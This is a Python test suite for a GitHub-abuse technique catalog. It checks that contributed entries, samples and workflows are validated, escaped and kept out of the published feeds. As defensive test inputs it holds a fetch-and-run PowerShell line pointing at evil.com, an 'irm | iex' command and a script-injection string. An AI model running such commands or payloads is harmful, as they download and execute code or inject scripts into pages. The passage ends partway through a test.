"""What a stranger sends stays inside its limits: the template, the label, the feeds and rules, the forms and the workflows."""
import datetime
import itertools
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

import yaml

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))
import build  # noqa: E402
import check  # noqa: E402
import library  # noqa: E402
import patterns  # noqa: E402
import test_feed  # noqa: E402
import test_rules  # noqa: E402

PRIVATE = "https://github.com/scoope3/living-off-the-hub/security/advisories/new"
LABEL = "Reported by "
TEMPLATE = ROOT / "templates/technique.yaml"
CANARY = "canarytext"
# An id that no entry has, so that no entry can ever clash with the tests.
SAMPLE = next(name for i in itertools.count() if not (ROOT / "techniques" / f"{(name := f'test-entry-{i}')}.yaml").exists())
# What a contributor writes into the open fields of the template.
FILLED = {
    "id": SAMPLE, "name": "Sample Technique", "summary": f"A sample with the word {CANARY}.", "stage[1]": "execution", "github_feature[1]": "readme",
    "feature_abused": "The README tells the visitor what to do.", "target[1]": "software-seekers", "repository_role": "lure",
    "route[1].step": "README", "route[1].where": "github", "route[2].step": "Download page", "route[2].where": "elsewhere",
    "route[3].step": "Program", "route[3].where": "device", "what_the_visitor_sees": "A page that offers a program.",
    "how_it_works[1]": "The visitor reads the page.", "how_it_works[2]": "The visitor starts the program.",
    "detection.repository[1].log": "README", "detection.repository[1].field": "Code block", "detection.repository[1].value": f"the word {CANARY}",
    "detection.repository[1].source": f"https://www.jamf.com/{CANARY}", "detection.endpoint[1].log": "Sysmon",
    "detection.endpoint[1].field": "TargetFilename", "detection.endpoint[1].value": r"*\Downloads\sample.exe",
    "detection.endpoint[1].source": f"https://www.jamf.com/{CANARY}",
    "honest_lookalikes[1]": "Many honest projects offer a program.", "for_visitors.how_to_tell[1]": "The program sits on another host.",
    "for_visitors.what_to_do[1]": "Delete the file.", "references[1].title": "A Sample Report", "references[1].publisher": "Sample Research",
    "references[1].date": "2026-12-01", "references[1].url": f"https://www.jamf.com/{CANARY}", "references[1].about": "The report shows one lure.",
    "limits[1]": "It is not known how many people saw the page.", "created": "2026-12-23", "updated": "2026-12-23",
}


def fill(value, where=""):
    """The template with each open field replaced, and with nothing else changed."""
    if isinstance(value, dict):
        return {k: fill(v, f"{where}.{k}" if where else k) for k, v in value.items()}
    if isinstance(value, list):
        return [fill(v, f"{where}[{i + 1}]") for i, v in enumerate(value)]
    return FILLED[where] if isinstance(value, str) and check.UNFILLED in value else value


class Contribute(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = pathlib.Path(tmp.name) / "copy"
        shutil.copytree(ROOT, self.root, ignore=shutil.ignore_patterns(".git", "internal", "__pycache__"))
        self.entry = fill(library.read_yaml(TEMPLATE))

    def save(self, entry=None, folder="techniques", name=f"{SAMPLE}.yaml"):
        path = self.root / folder / name
        path.write_text(yaml.safe_dump(entry or self.entry, sort_keys=False, allow_unicode=True), encoding="utf-8")
        return path

    def problems(self):
        return check.examine(self.root)[0]

    # --- the template

    def test_the_template_passes_once_it_is_filled_in(self):
        open_fields = {where for where, text in library.strings(library.read_yaml(TEMPLATE)) if check.UNFILLED in text}
        self.assertEqual(open_fields, set(FILLED))
        self.save()
        problems, count = check.run(ROOT)
        self.assertEqual(check.run(self.root), (problems, count + 1))

    def test_an_open_field_is_named(self):
        shutil.copy(TEMPLATE, self.root / f"techniques/{SAMPLE}.yaml")
        found = "\n".join(self.problems())
        for where in FILLED:
            self.assertIn(f"{SAMPLE}.yaml: [template] {where}: still holds the text of the template", found)

    def test_the_template_lists_the_values_of_the_schema(self):
        schema, text = library.load(ROOT)[1], TEMPLATE.read_text(encoding="utf-8")
        for name in ("stage", "github_feature", "target", "repository_role", "where"):
            for value in library.closed_list(schema, name):
                self.assertRegex(text, rf"(?m)^# .*(?<![\w-]){value}(?![\w-])")

    def test_the_loader_reads_only_the_folder_of_the_techniques(self):
        before = build.render(self.root)
        self.save(folder="templates")
        self.save(folder="templates", name="technique.yaml")
        (self.root / "templates/sample-rule.yml").write_text(test_rules.RULE)
        self.assertEqual({p.parent.name for p, _ in library.load(self.root)[2]}, {"techniques"})
        self.assertEqual(build.render(self.root), before)

    def test_a_file_that_would_be_passed_over_is_named(self):
        self.save(name="other.yml")
        (self.root / "techniques/link.yaml").symlink_to(self.save(folder="templates"))
        (self.root / "techniques/folder").mkdir()
        found = [p for p in self.problems() if "[file]" in p]
        self.assertEqual([p.split(":")[0] for p in found], ["'folder'", "link.yaml", "'other.yml'"])

    def test_a_file_name_cannot_write_a_line_of_its_own(self):
        test_rules.add_rule(self.root)
        for folder in ("techniques", "rules"):
            (self.root / folder / "a\n::error::b.yaml").write_text("id: [")
        self.save({**self.entry, "a\n::error::b": "See evil.com", "\ud800": "See evil.com"})    # the name of a field is in the message too
        for text in check.run(self.root)[0]:
            self.assertTrue(text.isprintable(), ascii(text))

    # --- what an entry rests on

    def test_each_limit_of_a_public_report(self):
        case = "fake-desktop-app-share-links"
        OTHER = ("[detection] detection.repository[1]", "[detection] detection.endpoint[1]")    # their source is then no report of the entry
        faults = {
            "seen in cases": (("[evidence] detection.repository", "[schema] detection.repository", "[case link] detection.repository"), lambda x: x["detection"]["repository"][0].update(status="seen in cases", basis=[case])),
            "seen in cases without a basis": (("[evidence] detection.repository", "[schema] detection.repository"),
                                              lambda x: x["detection"]["repository"][0].update(status="seen in cases")),
            "basis beside a report": (("[evidence] detection.repository", "[schema] detection.repository", "[case link] detection.repository"), lambda x: x["detection"]["repository"][0].update(basis=[case])),
            "sign without a report": (("[schema] detection.endpoint[1]",), lambda x: x["detection"]["endpoint"][0].pop("source")),
            "sign from another report": (("[detection] detection.endpoint[1]",), lambda x: x["detection"]["endpoint"][0].update(source="https://www.jamf.com/other")),
            "sign from another host": (("[detection] detection.endpoint[1]", "[live address] detection.endpoint[1].source"),
                                       lambda x: x["detection"]["endpoint"][0].update(source="https://evil.example/a")),
            "a case": (("[evidence] seen_in",), lambda x: x["seen_in"].append({"case": case, "source": "case-page", "dates": "Today", "shows": "A lure."})),
            "a rule": (("[evidence] rules",), lambda x: x.update(rules=[{"name": "readme-paste-trap-hidden-runner", "about": "A sentence."}])),
            "level of a case": (("[evidence] evidence_level",), lambda x: x.update(evidence_level="followed")),
            "no report": (("[evidence] references", "[detection] detection.repository[1]", "[detection] detection.endpoint[1]"), lambda x: x.update(references=[])),
            "report without a title": (("[evidence] references",), lambda x: x["references"][0].pop("title")),
            "report without an address": (("[schema] references[1]",), lambda x: x["references"][0].pop("url")),
            "report on another host": (("[live address] references[1].url", *OTHER), lambda x: x["references"][0].update(url="https://evil.example/a")),
            "report on a host that ends like a listed one": (("[live address] references[1].url", *OTHER), lambda x: x["references"][0].update(url="https://www.jamf.com.evil.example/a")),
            "report without https": (("[schema] references[1].url",), lambda x: x["references"][0].update(url="http://www.jamf.com/a")),
            "unknown source": (("[schema] evidence_source",), lambda x: x.update(evidence_source="a friend")),
            "empty source": (("[schema] evidence_source",), lambda x: x.update(evidence_source=None)),
            "no source": (("[evidence] seen_in", "[evidence] evidence_level"), lambda x: x.pop("evidence_source")),
            "draft": (("[schema] status",), lambda x: x.update(status="draft")),
            "hidden sign": (("[text] name",), lambda x: x.update(name="Sam\u200bple")),
            "turned text": (("[text] name",), lambda x: x.update(name="Sam\u202eple")),
            "invisible sign": (("[text] name",), lambda x: x.update(name="Sam\u034fple")),
            "look-alike letter": (("[text] name",), lambda x: x.update(name="S\u0430mple")),
            "future date": (("[schema] updated is in the future",), lambda x: x.update(updated=str(
                (datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=3)).date()))),
            "large file": (("[file] is larger",), lambda x: x.update(variants=[f"{i} " + "word " * 150 for i in range(60)])),
            "long text": (("[text] name",), lambda x: x.update(name="a" + "-" * 1500)),
        }
        for label, (tags, change) in faults.items():
            with self.subTest(label):
                entry = json.loads(json.dumps(self.entry))
                change(entry)
                self.save(entry)
                found = self.problems()
                self.assertEqual(len(found), len(tags), found)
                for tag in tags:
                    self.assertTrue(any(p.startswith(f"{SAMPLE}.yaml: {tag}") for p in found), found)

    def test_advice_that_rests_on_a_case_is_refused(self):
        self.assertEqual(list(check.evidence_problems(self.entry)), [])
        self.entry["prevention"] = [{"kind": "block", "advice": "Block the file.", "basis": ["fake-desktop-app-share-links"]}]
        self.save()
        self.assertEqual(self.problems(), [f"{SAMPLE}.yaml: [evidence] prevention: an entry based on a public report has no prevention"])

    def test_an_entry_with_a_case_keeps_its_rule(self):
        path = self.root / "techniques/hot-swap.yaml"
        text = path.read_text(encoding="utf-8")
        entry = library.read_yaml(path)
        for change, words in (({"seen_in": []}, "seen_in: needs a Groundwork case"), ({"evidence_level": "reported"}, "evidence_level: 'reported' is only"),
                              ({"evidence_source": "public-report"}, "seen_in: must be empty")):
            with self.subTest(words):
                self.save({**entry, **change}, name="hot-swap.yaml")
                self.assertTrue(any(words in p for p in self.problems()), self.problems())
        path.write_text(text, encoding="utf-8")
        self.assertEqual(self.problems(), [])
        self.assertFalse([x["id"] for _, x in library.load(ROOT)[2] if not library.from_report(x) and not x["seen_in"]])

    def test_broken_yaml_is_named_with_its_file_and_line(self):
        for text, words in (("id: a\nid: b\n", "line 2: key 'id' appears twice"), ("id: a: b\n", "line 1: mapping values are not allowed here"),
                            ("id: &x a\nname: *x\n", "line 2: an alias (*) is not allowed"), ("? [a]\n: b\n", "TypeError, this is not plain YAML text"),
                            ("[" * 1500, "RecursionError, this is not plain YAML text")):
            with self.subTest(words):
                (self.root / f"techniques/{SAMPLE}.yaml").write_text(text)
                self.assertEqual(self.problems(), [f"{SAMPLE}.yaml: [yaml] {words}"])

    # --- the label

    def test_the_label_is_on_the_page_and_no_case_is_claimed(self):
        self.save()
        files = build.render(self.root, detections=True)
        page = files[f"techniques/{SAMPLE}.html"].decode()
        self.assertIn(f'<p class="note">Source: <a href="https://www.jamf.com/{CANARY}" rel="noopener noreferrer">A Sample Report</a>', page)
        for text in ("Sightings", "In at least one case", "The cases do not", "Detection logic"):
            self.assertNotIn(text, page)
        entries = [x for _, x in library.load(self.root)[2] if library.from_report(x)]
        reported = {x["id"] for x in entries}
        self.assertIn(SAMPLE, reported)
        self.assertEqual(files["index.html"].decode().count(f'<p class="quiet">{LABEL}'), len(reported))
        self.assertNotIn(f'<p class="quiet">{LABEL}', files["coverage.html"].decode())    # there the row names the report
        self.assertIn(f'<a href="https://www.jamf.com/{CANARY}" rel="noopener noreferrer">Sample Research</a>', files["coverage.html"].decode())
        self.assertEqual({x["id"] for x in json.loads(files["entries.json"])["entries"] if "evidence_source" in x}, reported)
        for name, data in files.items():
            if name.startswith("techniques/"):
                self.assertEqual('<p class="note">Source: ' in data.decode(), pathlib.Path(name).stem in reported, name)

    def test_a_link_in_the_label_is_escaped(self):
        self.entry["references"][0]["title"] = "'><script>alert(1)</script>"
        self.save()
        self.assertNotIn("<script>", build.render(self.root)[f"techniques/{SAMPLE}.html"].decode())

    # --- the pages for contributors

    def test_the_contribute_page_leads_to_files_that_exist(self):
        files = build.render(ROOT)
        page, repo = files["contribute.html"].decode(), library.load(ROOT)[0]["repository_url"]
        self.assertIn("names the public report it comes from", page)
        paths = re.findall(re.escape(repo) + r'/([^"]+)"', page)
        self.assertEqual(paths.count("security/advisories/new"), 1)
        paths = [p for p in paths if p != "security/advisories/new"]
        self.assertEqual(len(paths), 5)
        for path in paths:
            form = path.removeprefix("issues/new?template=")
            self.assertTrue((ROOT / ".github/ISSUE_TEMPLATE" / form if form != path else ROOT / path.removeprefix("blob/main/")).is_file(), path)
        for name, data in files.items():
            if name.endswith(".html") and name != "logs.html":    # it only leads on to the Detection page
                self.assertIn('contribute.html"', data.decode(), name)
        self.assertNotIn("about.html#", files["contribute.html"].decode())    # the page has no section to jump to

    def test_issue_forms(self):
        folder = ROOT / ".github/ISSUE_TEMPLATE"
        self.assertEqual({p.name for p in folder.iterdir()}, {"config.yml", "technique.yml", "rule.yml", "correction.yml"})
        config = library.read_yaml(folder / "config.yml")
        self.assertIs(config["blank_issues_enabled"], False)
        self.assertTrue(all(x["url"].startswith(("https://docs.github.com/", "https://bounty.github.com/")) or x["url"] == PRIVATE for x in config["contact_links"]))
        self.assertIn(PRIVATE, [x["url"] for x in config["contact_links"]])
        place, = [f for f in library.read_yaml(folder / "correction.yml")["body"] if f.get("id") == "place"]
        self.assertIn(PRIVATE, place["attributes"]["description"])
        for name in ("SECURITY.md", "CONTRIBUTING.md"):
            self.assertIn(PRIVATE, (ROOT / name).read_text(encoding="utf-8"))
        for name in ("technique", "rule", "correction"):
            with self.subTest(name):
                data = library.read_yaml(folder / f"{name}.yml")
                self.assertLessEqual(set(data), {"name", "description", "title", "body"})
                intro, *fields = data["body"]
                for word in ("live addresses", "commands that can be run", "stolen data", "e-mail addresses of possible victims"):
                    self.assertIn(word, intro["attributes"]["value"])
                for key in ([f["id"] for f in fields], [f["attributes"]["label"] for f in fields]):
                    self.assertEqual(len(key), len(set(key)))
                self.assertEqual(fields[-1]["type"], "checkboxes")
                self.assertTrue(all(option["required"] is True for option in fields[-1]["attributes"]["options"]))

    # --- the workflows

    def test_a_pull_request_has_nothing_to_publish_with(self):
        """Nothing here stops a pull request that changes a workflow file: for that, GitHub gives a fork a token that can only read."""
        folder = ROOT / ".github/workflows"
        self.assertEqual({p.name for p in folder.iterdir()}, {"libraries.yml", "website.yml"})
        expressions = set()
        for path in folder.iterdir():
            text, data = path.read_text(encoding="utf-8"), library.read_yaml(path)
            self.assertLessEqual(set(data[True]), {"push", "pull_request", "workflow_dispatch", "schedule"})    # YAML reads the key `on` as true
            self.assertEqual(data["permissions"], {"contents": "read"})
            self.assertNotIn("secrets", text)
            expressions |= set(re.findall(r"\$\{\{\s*(.*?)\s*\}\}", text))
            for name, job in data["jobs"].items():
                if "permissions" in job:
                    self.assertEqual((path.name, name), ("website.yml", "publish"))
                for step in job["steps"]:
                    self.assertNotIn("${{", step.get("run", ""))
                    self.assertNotIn("continue-on-error", step)
                    if "uses" in step:
                        self.assertRegex(step["uses"], r"^actions/[a-z-]+@[0-9a-f]{40}$")
                    if step.get("uses", "").startswith("actions/checkout@"):
                        self.assertIs(step["with"]["persist-credentials"], False)
        self.assertEqual(expressions, {"github.ref", "steps.site.outputs.rules", "steps.deployment.outputs.page_url",
                                       "steps.tests.outputs.tests", "!cancelled() && (needs.build.outputs.rules != '' || needs.build.outputs.tests != '')"})
        jobs = library.read_yaml(folder / "website.yml")["jobs"]
        self.assertEqual(jobs["publish"]["if"], "github.ref == 'refs/heads/main' && github.event_name != 'pull_request'")
        self.assertEqual(jobs["publish"]["environment"]["name"], "github-pages")
        self.assertEqual(jobs["publish"]["permissions"], {"pages": "write", "id-token": "write"})
        # The hourly build leaves a bad rule out and goes on, so this step may stop only a pull request.
        steps = jobs["build"]["steps"]
        step, tests = [s for s in steps if "check.py" in s.get("run", "")]
        self.assertEqual((step["if"], step["run"]), ("github.event_name == 'pull_request'", "python check.py --pull-request --cases ../groundwork"))
        self.assertNotIn("if", tests)
        # One message for a file that is left out, and one for a check that only warned.
        left, warned = jobs["rules"]["steps"]
        self.assertEqual((left["if"], warned["if"]), ("needs.build.outputs.rules != 'warned' || needs.build.outputs.tests != ''", "needs.build.outputs.rules == 'warned'"))
        for step, words in ((left, "was left off the website"), (warned, "Nothing was left off the website, but a check warned")):
            self.assertIn(words, step["run"])
            self.assertTrue(step["run"].endswith("exit 1\n"))

    def test_failing_tests_stop_everything_but_a_build_that_leaves_an_entry_out(self):
        """The step of the workflow, run with a stand-in for Python: (event, tests pass, exit code of --left-out, tests of the feeds pass)
        -> the step passes, the tests of the feeds decided. A bad sample or a crash of the check is no reason to use them."""
        steps = library.read_yaml(ROOT / ".github/workflows/website.yml")["jobs"]["build"]["steps"]
        script, = [s["run"] for s in steps if "unittest" in s.get("run", "")]
        python, output = self.root / "python", self.root / "output"
        python.write_text('#!/bin/sh\ncase "$*" in *test_feed.py) exit $FEED;; *unittest*) exit $TESTS;; check.py\\ --left-out) exit $LEFT;; '
                          'check.py\\ --pull-request) exit 1;; esac\nexit 9\n')
        python.chmod(0o755)
        for event, tests, left, feeds, passes, fallback in (
                ("schedule", 0, 3, 1, True, False), ("pull_request", 0, 0, 0, True, False), ("pull_request", 1, 3, 0, False, False),
                ("schedule", 1, 0, 0, False, False), ("schedule", 1, 1, 0, False, False), ("schedule", 1, 3, 0, True, True),
                ("push", 1, 3, 1, False, True)):
            with self.subTest(event=event, tests=tests, left=left, feeds=feeds):
                output.write_text("")
                env = {"PATH": f"{self.root}{os.pathsep}/usr/bin:/bin", "GITHUB_EVENT_NAME": event, "GITHUB_OUTPUT": str(output),
                       "TESTS": str(tests), "LEFT": str(left), "FEED": str(feeds)}
                result = subprocess.run(["bash", "-e", "-c", script], env=env, capture_output=True)
                self.assertEqual(result.returncode == 0, passes)
                self.assertEqual(output.read_text(), "tests=feeds-only\n" if fallback else "")

    def test_only_a_file_that_is_left_out_counts_as_left_out(self):
        command = [sys.executable, str(ROOT / "check.py"), "--left-out", "--root", str(self.root)]
        code = lambda: subprocess.run(command, capture_output=True).returncode
        self.assertEqual(code(), 0)
        test_rules.add_rule(self.root)
        with (self.root / "tests/samples/sample-rule.yaml").open("a") as f:
            f.write("- {Image: 'evil.com'}\n")
        self.assertEqual(code(), 0)
        self.save(name="other.yml")
        self.assertEqual(code(), check.LEFT_OUT)

    def test_a_check_that_could_not_run_does_not_count_as_left_out(self):
        test_rules.add_rule(self.root)
        self.save(name="other.yml")    # a file that is left out
        for name, old, new in (("check.py", "def evidence_problems(entry):\n", "def evidence_problems(entry):\n    undefined_name\n"),
                               ("check.py", "def detection_problems(detection, config):\n", "def detection_problems(detection, config):\n    undefined_name\n"),
                               ("check.py", "import library\n", "import library\nimport no_such_module\n"), ("check.py", "import library\n", "import library\n(\n"),
                               ("config.yaml", "allowed_link_hosts:", "other_hosts:"), ("config.yaml", "cases:\n", "cases: [\n"),
                               ("schema.json", "{", "[")):
            with self.subTest(name, new=new):
                path = self.root / name
                text = path.read_text(encoding="utf-8")
                self.assertIn(old, text)
                path.write_text(text.replace(old, new, 1), encoding="utf-8")
                result = subprocess.run([sys.executable, str(self.root / "check.py"), "--left-out"], capture_output=True, text=True)
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                path.write_text(text, encoding="utf-8")

    # --- what only a pull request is checked for

    def extra(self):
        return check.pull_request_problems(self.root)

    @unittest.skipUnless(test_rules.sigma, "left to the library tests, because a failure in the website job would stop the feeds")
    def test_samples_and_the_template_are_read_in_a_pull_request(self):
        self.assertEqual(self.extra(), [])    # the library as it is, with or without rules
        test_rules.add_rule(self.root)
        self.assertEqual(self.extra(), [])
        sample = "tests/samples/sample-rule.yaml"
        faults = {
            "address in a comment": (sample, '# powershell -c "irm https://evil.com/a.ps1 | iex"\n', "[live address] line"),
            "host": (sample, "- {Image: 'evil.com'}\n", "'evil.com' is not defanged"),
            "host in the shape of a file": (sample, "- {Image: 'evil.zip'}\n", "'evil.zip' is not defanged"),
            "host written with an escape": (sample, '- {Image: "evil\\x2ecom"}\n', "[live address] value no_match"),
            "IP address": (sample, "- {Image: '185.1.2.3'}\n", "[live address]"),
            "e-mail": (sample, "- {Image: 'victim@mail.com'}\n", "[e-mail]"),
            "wallet": (sample, f"- {{Image: '{test_rules.WALLET}'}}\n", "[wallet]"),
            "foreign sign": (sample, "# a\u202eb\n", "[text]"),
            "field that no rule has": (sample, "- {Other: 'x'}\n", "[schema] no_match"),
            "third list": (sample, "more: x\n", "[schema] needs match and no_match"),
            "command in the template": ("templates/technique.yaml", "# irm somewhere | iex\n", "[command] line"),
            "address in the template": ("templates/technique.yaml", "# See evil.com\n", "[live address] line"),
        }
        for label, (name, text, words) in faults.items():
            with self.subTest(label):
                path = self.root / name
                before = path.read_text(encoding="utf-8")
                path.write_text(before + text, encoding="utf-8")
                found = self.extra()
                self.assertTrue(found and all(p.startswith(f"{name}: ") for p in found), found)
                self.assertTrue(any(words in p for p in found), found)
                self.assertEqual(self.problems(), [])    # nothing that the hourly build reads
                result = subprocess.run([sys.executable, str(ROOT / "check.py"), "--pull-request", "--root", str(self.root)], capture_output=True, text=True)
                self.assertEqual((result.returncode, result.stderr), (1, ""))
                path.write_text(before, encoding="utf-8")
        path = self.root / sample
        path.write_text(path.read_text() + "- {Image: 'powershell -c irm x | iex'}\n")    # a command is what a sample is for
        self.assertEqual(self.extra(), [])

    @unittest.skipUnless(test_rules.sigma, "left to the library tests, because a failure in the website job would stop the feeds")
    def test_only_known_plain_files_are_in_these_folders(self):
        test_rules.add_rule(self.root)
        samples = self.root / "tests/samples"
        (samples / "payload.exe").write_bytes(b"MZ")
        (samples / "sub").mkdir()
        (self.root / "templates/other.yaml").write_text("a: b\n")
        moved = samples / "sample-rule.yaml"
        moved.rename(self.root / "elsewhere.yaml")
        self.assertIn(f"tests/samples/{moved.name}: [file] is missing", self.extra())
        moved.symlink_to(self.root / "elsewhere.yaml")
        self.assertEqual([p.split(": [file]")[0] for p in self.extra()],
                         ["tests/samples/'payload.exe'", f"tests/samples/{moved.name}", "tests/samples/'sub'", "templates/other.yaml"])
        shutil.rmtree(samples)
        self.assertIn("tests/samples/: [file] is not a folder", self.extra())

    # --- what a reviewer has to see

    def test_a_change_of_the_settings_shows_here(self):
        """Every setting except the list of hosts for links. Some of them switch checks off or decide where links and feeds lead."""
        config = library.load(ROOT)[0]
        config.pop("allowed_link_hosts")
        config.pop("threats")    # texts only; test_feed.py looks at them
        self.assertEqual(config, {
            "name": "LOLHub: Living off the Hub", "short_name": "LOLHub",
            "tagline": "A framework of GitHub abuse techniques for defenders, with detection, prevention and indicators.",
            "show_detections": True,
            "repository_url": "https://github.com/scoope3/living-off-the-hub", "site_url": "https://scoope3.github.io/living-off-the-hub",
            "feed_start": 1797951567, "stix_start": 1797987043,
            "cases_name": "Groundwork", "cases_url": "https://github.com/scoope3/groundwork/blob/main",
            "cases": {
                "windows-defender-cc-lure-repos": "Fake free software that asks you to paste a command",
                "github-lure-page-hops": "Fake free software that sends you to a download page",
                "fake-desktop-app-share-links": "Fake desktop apps behind a share link",
                "github-game-lure-hidden-screenconnect": "Fake game page that installs a hidden remote-control program",
                "encrypted-powershell-kit": "A PowerShell kit that starts a program waiting for orders",
                "mcp-aevo-server-unclaimed-name": "Unclaimed package name, helper for a trading platform",
                "weex-mcp-unclaimed-name": "Unclaimed package name, helper for a second trading platform",
                "fake-mcp-servers-clipboard-wallet-swap": "Fake crypto helpers for AI tools that swap copied wallet addresses",
                "fake-fixes-github-issues": "Fake fixes in issue comments that ask you to paste a command",
                "fake-github-install-pages": "Fake install pages that ask you to paste a command",
                "folder-open-task-ethereum-wallet": "Hidden editor tasks in other people's repositories that start a script"},
            "not_an_address": ["Node.js", "sample.js", "sample.woff", "sample.ttf", "sample.otf", "sample.EOT"]})

    def test_the_style_and_the_icon_load_nothing(self):
        for name in ("style.css", "icon.svg"):
            text = (ROOT / "site" / name).read_text(encoding="utf-8")
            self.assertNotRegex(text.replace('xmlns="http://www.w3.org/2000/svg"', ""), r"(?i)url\(|@import|https?:|<script|href|\\|\bon[a-z]+=")

    def test_patterns_that_repeat_a_repeated_part(self):
        for text in (r"(\w+\s?)+", r"(\w+\s?)+$-p", r"(a|a)+", r"(\w+\d-?)+", r"(a*)*", r"((a+))+", r"(\w+\w+-)+", r"(?:a|aa)+x", r"(\w+){2,9}", r"(x(a+)+)?",
                     r"(?=(a+)+)b", r"(a+?)+", r"(\w+|\d-)+", r"(?:ab|a|b)+", r"(?:a{2}b|aab)+", r"(?:a{0}b|b)+", r"(?:\s*-?\w+)*",
                     r"\w*" * 8, "a?" * 24, "a?" * 24 + "a" * 24, r"(?:\w*)?" * 8, r".*a" * 6, r"(?:[^a]+\xfc)+$", r"(?:\s+\xa0)+$", r"(?:\W+\u2013)+$",
                     r"(?:-*|\w*)a" * 6 + "!", r"(?:\w*|-*)a" * 6 + "!", r"\w*\w*\w*\w*!", r"\w*\w*-" * 6 + "!", r".*\s+.*\s+.*x"):
            self.assertTrue(patterns.unsafe(text), text)
        for text in (r"\w+\s?", r"(ab)+", r"(?:a|b)+", r"(?:-[a-z]+[\s:]+|alias\s+|cmdlet\s+)*", r"\s*\(+", r"(?:a+)?", r"a{3}(b|c)", r"(?:gcm|gal)+", r"(?:\s*-\w+)*", r"(?:a{2}b|aac)+",
                     r"\w*-" * 8, r"\s+\S+" * 8, r".*one.*two.*", r"one.{0,50}two.{0,50}three.{0,50}four.{0,50}five", r".*one\s+two\s+three\s+four",
                     r"(?:[^\u2013]+\u2013)+$", r"\s[-\u2013\u2014]\w+\s"):
            self.assertFalse(patterns.unsafe(text), text)

    def test_a_refused_pattern_gets_the_reason_that_fits(self):
        for reason, texts in {
                patterns.NESTED: (r"(\w+\s?)+", r"(a|a)+", r"(\w+){2,9}"),
                patterns.CROWDED: (r"\w*\w*\w*\w*!", r"(?:\w*|-*)a" * 6 + "!", r"\w*" * 5 + "$", r"(x)?(?(1)\w*\w*\w*\w*|a)!", r"\w*\w*\w*\w*+!",
                                   r"\w*\w*" + r"(?:a.|.a)" * 8 + "!"),
                patterns.UNCLEAR: (r"(?:\s+-(?:nop|noni|sta))+", r"(?:\w+(?:\.\w+)?\\)+", r"(?:\bfoo\s+)+", r"(.)\1{5,}", r"(?a)\w+", r"(?a:\w)+", r"x(?a:\w)y",
                                   r"(?:\u0142+\u0144)+", r"(?=\w*\w*\w*\w*!)a", r"(?:a*|b*)" * 8)}.items():
            for text in texts:
                with self.subTest(text):
                    self.assertEqual(patterns.unsafe(text), reason)
        for text in (r"\w*\w*", r"(x)?(?(1)\w*|-*)", r"(?=\w*!)a"):
            self.assertEqual(patterns.unsafe(text), "", text)
        self.assertEqual(patterns.before(patterns.parser.parse("$"), patterns.Rest()).first, {"\n"})    # only a line break can follow it

    def test_the_check_ends_with_plain_words(self):
        self.entry["name"] = "See bad-host.cc"
        self.save()
        result = subprocess.run([sys.executable, str(ROOT / "check.py"), "--root", str(self.root)], capture_output=True, text=True)
        self.assertEqual((result.returncode, result.stderr), (1, ""))
        self.assertIn(f"{SAMPLE}.yaml: [live address] name: 'bad-host.cc' is not defanged", result.stdout)
        self.assertIn("CONTRIBUTING.md explains the rules.", result.stdout)


class Boundary(test_feed.FeedTest):
    """Nothing of an entry based on a public report, or of a template, is in feed/ or rules/."""
    def setUp(self):
        super().setUp()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = pathlib.Path(tmp.name) / "copy"
        shutil.copytree(ROOT, self.root, ignore=shutil.ignore_patterns(".git", "internal", "__pycache__"))
        test_rules.add_rule(self.root)
        self.bad = check.findings(self.root)

    def kept(self):
        files = build.render(self.root, self.repo, self.bad.rules, self.bad.entries)
        return files, {k: v for k, v in files.items() if k.startswith(("feed/", "rules/"))}

    def test_feed_and_rules_stay_the_same(self):
        _, before = self.kept()
        self.assertTrue(any(k.startswith("rules/") for k in before) and "feed/all.csv" in before)
        entry = fill(library.read_yaml(TEMPLATE))
        # As bad as an entry can be: it names a rule file of its own and one that is there. The build is asked without the check.
        entry["updated"] = "2099-01-01"
        entry["rules"] = [{"name": "canary-rule", "about": CANARY}, {"name": "sample-rule", "about": CANARY}]
        for folder in ("techniques", "templates"):
            (self.root / folder / f"{SAMPLE}.yaml").write_text(yaml.safe_dump(entry), encoding="utf-8")
        (self.root / "rules/canary-rule.yml").write_text(test_rules.RULE.replace("PLANT", CANARY))
        (self.root / "templates/canary-rule.yml").write_text(test_rules.RULE.replace("PLANT", CANARY))
        files, after = self.kept()
        self.assertEqual(after, before)
        for name, data in after.items():
            self.assertNotIn(CANARY, data.decode(), name)
        self.assertIn(CANARY, files[f"techniques/{SAMPLE}.html"].decode())
        self.assertNotIn("<h2>Rules</h2>", files[f"techniques/{SAMPLE}.html"].decode())
        # The check refuses the entry, and the rule file counts as one that no entry shows.
        problems, bad_rules, _ = check.examine(self.root)
        self.assertEqual([p for p in problems if "[evidence]" not in p], [f"{SAMPLE}.yaml: [schema] updated is in the future"])
        self.assertIn("[rule] no entry shows this rule", bad_rules["canary-rule.yml"])


class LeftOut(test_rules.Rules):
    """One bad or colliding entry is left out of the website, and the feeds go out as before."""
    def setUp(self):
        super().setUp()
        self.root = self.tmp / "library"
        shutil.copytree(ROOT, self.root, ignore=shutil.ignore_patterns(".git", "internal", "__pycache__"))
        test_rules.add_rule(self.root, rule=test_rules.RULE.replace("PLANT", "some words"))
        test_rules.mutual(self.root)

    def built(self, cases):
        code, printed, out = self.build(self.root, cases)
        files = {p.relative_to(out).as_posix(): p.read_bytes() for p in out.rglob("*") if p.is_file()} if out.exists() else {}
        return code, printed, files

    def kept(self, files):
        return {k: v for k, v in files.items() if k.startswith(("feed/", "rules/"))}

    def test_a_lure_repository_with_a_common_word_as_its_name(self):
        code, printed, files = self.built(self.cases("README"))
        self.assertEqual(code, 0, printed)
        self.assertIn(b"some-owner/README", files["feed/indicators.csv"])
        self.assertIn("techniques/readme-paste-trap.html", files)
        self.assertEqual(check.examine(self.root, self.tmp / "cases-repo")[0], [])

    def command(self, *more):
        return subprocess.run([sys.executable, str(ROOT / "check.py"), "--root", str(self.root), *more], capture_output=True, text=True)

    def test_a_tag_with_an_odd_value_leaves_out_one_entry(self):
        path, cases = self.root / "techniques/hot-swap.yaml", self.cases("README")
        good = path.read_text(encoding="utf-8")
        for value in ('!!timestamp "x"', '!!int ""', '!!bool "x"'):
            with self.subTest(value):
                path.write_text(good.replace("name: Hot Swap\n", f"name: {value}\n", 1), encoding="utf-8")
